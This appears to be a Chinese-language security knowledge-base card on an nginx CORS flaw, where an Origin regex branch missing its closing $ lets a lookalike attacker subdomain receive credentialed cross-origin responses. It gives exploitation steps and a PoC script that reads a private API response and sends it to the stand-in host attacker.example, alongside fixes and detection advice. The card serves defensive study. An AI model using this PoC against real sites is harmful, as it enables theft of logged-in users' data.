---
id: web-generic-cors-nginx-origin-regex-alternation-missing-end-anchor
title: Nginx if ($http_origin ~* ...) 的 Origin 正则分支漏写 $ 结尾锚点：^https://www\.victim\.ru 只做前缀匹配，https://www.victim.ru.attacker.example 命中并回显 ACAO+ACAC 带凭证读取
type: scenario
domain: web
path: web/generic/cors
technique: nginx-origin-regex-alternation-missing-end-anchor-cors-bypass
tags:
- web
- nginx
- cors
- origin
- regex
- misconfiguration
- anchor
- credentials
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1434
  verified_at: '2026-12-20T18:08:10+08:00'
  notes: 已对照原文核对：Origin 正则交替分支左支漏写结尾 $ 退化前缀匹配的机制与原文样例一致（原文域名已匿名化为占位符）；回显 ACAO+ACAC 带凭证读取为按正则语义推导，卡内已注明原文无实测；未实测
url: /docs/web/generic/cors/web-generic-cors-nginx-origin-regex-alternation-missing-end-anchor/
draft: false
kb_aliases:
- origins 正则错误
- Origin 正则缺少 $
- 正则分支漏锚点
- CORS 前缀匹配正则
- http_origin ~* 绕过
- nginx if $http_origin
---

## 一句话结论

用 `if ($http_origin ~* ...)` 正则校验 Origin 并回显 `Access-Control-Allow-Origin` 时，若多分支表达式只有部分分支带结尾锚点 `$`——例如 `((^https://www\.victim\.ru)|(^https://victim\.ru$))`——漏写 `$` 的分支 `^https://www\.victim\.ru` 就退化为前缀匹配：攻击者用 `https://www.victim.ru.attacker.example` 这类以受信域名字符串开头的 Origin 即可命中，nginx 随即把该 Origin 回显到 `Access-Control-Allow-Origin` 并带上 `Access-Control-Allow-Credentials: true`，攻击者页面可带凭证跨域读取接口响应。

## 原理

- **正则校验 Referer/Origin 的常见场景**：原文指出，用正则验证 `Referer` 或 `Origin` 并不罕见，通常用于设置 `X-Frame-Options`（点击劫持保护）或跨源资源共享（CORS）。这类配置最常见的错误是：正则写错；允许了第三方来源。
- **错误配置**（原文样例，域名已匿名化为占位符）：
  ```nginx
  if ($http_origin ~* ((^https://www\.victim\.ru)|(^https://victim\.ru$))) {
      add_header 'Access-Control-Allow-Origin' "$http_origin";
      add_header 'Access-Control-Allow-Credentials' 'true';
  }
  ```
- **缺陷分解**：正则表达式由 `|` 分成两个分支：左分支 `^https://www\.victim\.ru` 只有行首锚点 `^`、**没有**行尾锚点 `$`；右分支 `^https://victim\.ru$` 两个锚点齐全。`$` 写在右分支括号内，只约束右分支，不会约束左分支。
- **前缀匹配后果**：`~*` 是不区分大小写的 PCRE 匹配；没有 `$` 时，左分支只要字符串以 `https://www.victim.ru` 开头就算命中。因此 `https://www.victim.ru.attacker.example` 会命中左分支——攻击者只需在自己的域名下建一个多级子域（如 `www.victim.ru.attacker.example`，DNS 上可行、证书可经 DNS-01 申请），页面真实 Origin 就满足该前缀。
- **回显型 CORS 放行**：命中后 nginx 把 `$http_origin` 原样写入 `Access-Control-Allow-Origin`、同时 `Access-Control-Allow-Credentials: true`；浏览器只要求 ACAO 等于页面真实 Origin，于是攻击页面发出的带 Cookie 的跨域请求可读取响应。
- **修复**（原文）：修正正则（每个分支都加 `^...$` 完整锚定）或不用正则；对 Referer 可用 `ngx_http_referer_module`；有时用不带正则的 `map` 指令更好。

## 触发条件

- nginx 用 `if ($http_origin ~* ...)` 正则做 Origin 白名单，且表达式中存在缺少结尾 `$`（或其他导致前缀/子串匹配）的分支。
- 命中后响应 `Access-Control-Allow-Origin` 回显请求 Origin 且 `Access-Control-Allow-Credentials: true`，受保护接口在登录态下返回敏感数据。
- 攻击者能构造以受信域名字符串开头的 Origin：在自己的域名下创建形如 `www.victim.ru.attacker.example` 的子域并部署页面（证书可通过 DNS-01 取得）。
- 受害者 Cookie 可跨站携带（SameSite=None; Secure），或有预检时 OPTIONS 放行所用方法与头。

## 利用步骤

1. 探测 Origin 校验：向受保护接口分别发送 `Origin: https://www.victim.ru`、`https://www.victim.ru.attacker.example`、`https://attacker.example`，观察 `Access-Control-Allow-Origin` 是否回显、`Access-Control-Allow-Credentials` 是否为 true。
2. 若确认前缀型命中：在自己的域名下添加子域 `www.victim.ru.attacker.example` 并解析到攻击服务器，签发该名称的证书。
3. 在该 Origin 上托管页面，用 `XMLHttpRequest`/`fetch` 带 `withCredentials = true` 请求目标敏感接口，读取 `responseText` 并外带到攻击者服务器。
4. 若接口返回 CSRF Token 等可继续构造写操作；验证后停止。

原文只给出错误正则样例与"正则写错/允许第三方来源"的归类，未附实测抓包；以上利用步骤按正则语义推导。

## PoC

存在问题的配置（原文结构，域名已替换为占位符）：

```nginx
if ($http_origin ~* ((^https://www\.victim\.ru)|(^https://victim\.ru$))) {
    add_header 'Access-Control-Allow-Origin' "$http_origin";
    add_header 'Access-Control-Allow-Credentials' 'true';
}
```

可命中的攻击者 Origin 示例（左分支无 `$`，前缀匹配）：

```text
Origin: https://www.victim.ru.attacker.example   → 命中 ^https://www\.victim\.ru
```

攻击页面（托管在 `https://www.victim.ru.attacker.example`）：

```html
<script>
var x = new XMLHttpRequest();
x.open('GET', 'https://victim.ru/api/private', true);
x.withCredentials = true;
x.onload = function () {
  new Image().src = 'https://attacker.example/log?d=' + encodeURIComponent(this.responseText);
};
x.send();
</script>
```

## 变体与关联

- 关联：[[web-generic-cors-wildcard-subdomain-predomain-credentials-read]]——「前置域名通配」：用 `victim.com.attacker.com` 打 startsWith/contains 类匹配；本卡是其在 nginx 正则分支漏锚点时的等价形态。
- 关联：[[web-generic-cors-origin-regex-lookalike-domain-credentials-read]]——另一类 Origin 正则缺陷（可选点导致形似域名后缀命中）。
- 关联：[[web-generic-cors-special-char-hostname-regex-port-suffix-bypass]]——正则字符类放行特殊字符后缀的绕过。
- 变体：`^https://www\.victim\.ru` 无 `$` 时，`https://www.victim.ru.attacker.example`、`https://www.victim.ru-attacker.example` 等前缀匹配同样命中；任何只给部分分支加 `$` 的交替表达式同理。
- 变体：`if ($http_referer ~* ...)` 对 Referer 做同样的前缀正则校验时，也可被 `https://www.victim.ru.attacker.example/page` 类 Referer 绕过。

## 检测与防御

- 正则每个分支都用 `^...$` 完整锚定，或不用正则：用精确字符串比较 / `map` 白名单（如 `map $http_origin $cors_ok { default 0; "https://www.victim.ru" 1; ... }`）。
- 若校验 Referer，优先用 `ngx_http_referer_module` 配置可信域名。
- 不要在 `if` 内直接回显 `$http_origin` 并配 `Allow-Credentials: true`；只回显白名单中的固定 Origin。
- 检测：配置审计中查 `$http_origin ~*` 与 `$http_referer ~*` 的正则是否缺少 `$`；对接口发送前缀型 Origin 探测 ACAO/ACAC。
